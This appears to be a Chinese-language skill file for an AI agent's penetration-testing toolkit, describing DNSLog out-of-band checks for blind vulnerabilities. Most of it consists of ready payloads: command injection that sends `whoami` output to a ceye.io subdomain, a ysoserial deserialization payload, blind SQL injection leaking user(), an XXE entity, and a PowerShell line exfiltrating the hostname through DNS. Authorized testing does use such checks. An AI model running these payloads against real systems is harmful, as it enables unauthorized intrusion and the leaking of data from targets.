---
name: verify_dnslog
description: 在目标可出网但漏洞无回显时，使用DNSLog平台通过DNS查询外带验证漏洞利用成功
---

# DNSLog 外带验证

## 平台兼容性

| 平台 | 兼容性 | 说明 |
|------|--------|------|
| Linux | ✅ 完全支持 | nslookup/dig原生可用 |
| Windows | ✅ 完全支持 | nslookup/PowerShell可用 |
| macOS | ✅ 完全支持 | nslookup/dig原生可用 |

## 功能

使用DNSLog平台验证无回显漏洞的利用成功，通过DNS查询外带数据。

## 前置条件

- 可使用DNSLog平台（如ceye.io、dnslog.cn）
- 目标可出网（能解析DNS）

## 使用步骤

### 步骤 1: 获取DNSLog域名

访问 https://ceye.io 或其他DNSLog平台获取子域名：
```
{random}.ceye.io
```

### 步骤 2: 构造DNS查询Payload

#### Linux/macOS

```bash
# 基础测试
nslookup test.{random}.ceye.io

# 或dig
dig test.{random}.ceye.io

# 带出命令执行结果
curl http://{target_ip}:8080/vuln?param=`whoami`.{random}.ceye.io

# Java反序列化
java -jar ysoserial.jar URLDNS "http://{random}.ceye.io" > payload.ser
```

#### Windows (Command Prompt)

```cmd
:: 基础测试
nslookup test.{random}.ceye.io

:: 带出命令执行结果
:: 在易受攻击的目标上执行命令
```

#### Windows (PowerShell)

```powershell
# 基础测试
Resolve-DnsName -Name "test.{random}.ceye.io"

# 或使用nslookup
nslookup test.{random}.ceye.io

# Java反序列化
java -jar ysoserial.jar URLDNS "http://{random}.ceye.io" > payload.ser
```

### 步骤 3: 查看DNSLog结果

在DNSLog平台查看收到的DNS查询记录。

## 应用场景

| 漏洞类型 | 验证方式 |
|----------|----------|
| SQL盲注 | `load_file(concat('\\\\',user(),'.{random}.ceye.io\\a'))` |
| SSRF | 访问 `http://{random}.ceye.io` |
| 命令执行 | `ping -c 1 {random}.ceye.io` (Linux) / `ping -n 1 {random}.ceye.io` (Windows) |
| XML实体注入 | `<!ENTITY xxe SYSTEM "http://{random}.ceye.io">` |

## Windows命令执行Payload示例

```powershell
# Ping方式
ping -n 1 {random}.ceye.io

# PowerShell DNS查询
Resolve-DnsName -Name "test.{random}.ceye.io"

# 带数据外带
$hostname = $env:COMPUTERNAME
Resolve-DnsName -Name "$hostname.{random}.ceye.io"
```

## 关联Skill

- `shiro_rememberme_rce`: Shiro无回显验证
- `fastjson_124_rce`: Fastjson验证
- `weblogic_t3_deserialize`: Weblogic验证
